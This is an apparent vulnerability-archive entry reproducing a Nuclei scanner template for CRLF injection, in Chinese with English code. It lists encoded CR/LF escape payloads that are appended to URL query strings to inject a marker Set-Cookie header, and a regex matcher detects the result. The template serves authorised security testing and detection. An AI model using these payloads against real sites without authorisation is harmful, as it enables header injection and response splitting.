---
title: 'crlf-injection: CRLF Injection'
cve: ''
severity: 低危
type: ''
vendor: ''
product: CRLF Injection
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/crlf/crlf-injection.yaml
biupoc_url: https://poc.biu.life/ti/zNWwSZji5brjZkIhFb_g06rRWieOag8qYAZ4-JJeWt-bRIuF71HmNglp1p_a51U
references:
- https://owasp.org/www-community/vulnerabilities/CRLF_Injection
- https://www.imperva.com/learn/application-security/crlf-injection/
- https://www.acunetix.com/websitesecurity/crlf-injection/
- https://cwe.mitre.org/data/definitions/93.html
- https://www.veracode.com/security/crlf-injection/
- https://medium.com/@instatunnel/crlf-injection-injecting-new-lines-hijacking-responses-f3c8ceaae377
- https://www.kosli.com/blog/crlf-injection-explained-an-in-depth-guide/
- https://github.com/payload-box/crlf-injection-payload-list
- https://www.invicti.com/learn/crlf-injection
- https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-request-splitting-via-crlf-injection
---

# crlf-injection: CRLF Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zNWwSZji5brjZkIhFb_g06rRWieOag8qYAZ4-JJeWt-bRIuF71HmNglp1p_a51U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：CRLF Injection
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: crlf-injection

info:
  name: CRLF Injection
  author: pdteam
  severity: low
  metadata:
    max-request: 41
  tags: crlf,dast,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      escape:
        low:
          - "%00"
          - "%0a"
          - "%0a%20"
          - "%0d"
          - "%0d%09"
          - "%0d%0a"
          - "%0d%0a%09"
          - "%0d%0a%20"
          - "%0d%20"
          - "%20"
        medium:
          - "%20%0a"
          - "%20%0d"
          - "%20%0d%0a"
          - "%23%0a"
          - "%23%0a%20"
          - "%23%0d"
          - "%23%0d%0a"
          - "%23%oa"
          - "%25%30"
          - "%25%30%61"
          - "%2e%2e%2f%0d%0a"
          - "%2f%2e%2e%0d%0a"
          - "%2f..%0d%0a"
          - "%3f"
        high:
          - "%3f%0a"
          - "%3f%0d"
          - "%3f%0d%0a"
          - "%e5%98%8a%e5%98%8d"
          - "%e5%98%8a%e5%98%8d%0a"
          - "%e5%98%8a%e5%98%8d%0d"
          - "%e5%98%8a%e5%98%8d%0d%0a"
          - "%e5%98%8a%e5%98%8d%e5%98%8a%e5%98%8d"
          - "%u0000"
          - "%u000a"
          - "%u000d"
          - "\r"
          - "\r%20"
          - "\r\n"
          - "\r\n%20"
          - "\r\n\t"
          - "\r\t"

    fuzzing:
      - part: query
        type: postfix
        fuzz:
          - "{{escape}}Set-Cookie:crlfinjection=crlfinjection"

    stop-at-first-match: true
    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Set-Cookie\s*?:(?:\s*?|.*?;\s*?))(crlfinjection=crlfinjection)(?:\s*?)(?:$|;)'
# digest: 4a0a00473045022015c1830b995bcda913cc28864b15263881395c09ffeeb5dd5dad17d8f41378fd022100f157c7577fbeb68be85c3343f2c4ee02312f6e8fd577e55699f645a6a9fbd955:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_crlf-injection-crlf-injection.yaml`](../../pocs/2025/2025_crlf-injection-crlf-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/crlf/crlf-injection.yaml
- https://owasp.org/www-community/vulnerabilities/CRLF_Injection
- https://www.imperva.com/learn/application-security/crlf-injection/
- https://www.acunetix.com/websitesecurity/crlf-injection/
- https://cwe.mitre.org/data/definitions/93.html
- https://www.veracode.com/security/crlf-injection/
- https://medium.com/@instatunnel/crlf-injection-injecting-new-lines-hijacking-responses-f3c8ceaae377
- https://www.kosli.com/blog/crlf-injection-explained-an-in-depth-guide/
- https://github.com/payload-box/crlf-injection-payload-list
- https://www.invicti.com/learn/crlf-injection
- https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-request-splitting-via-crlf-injection
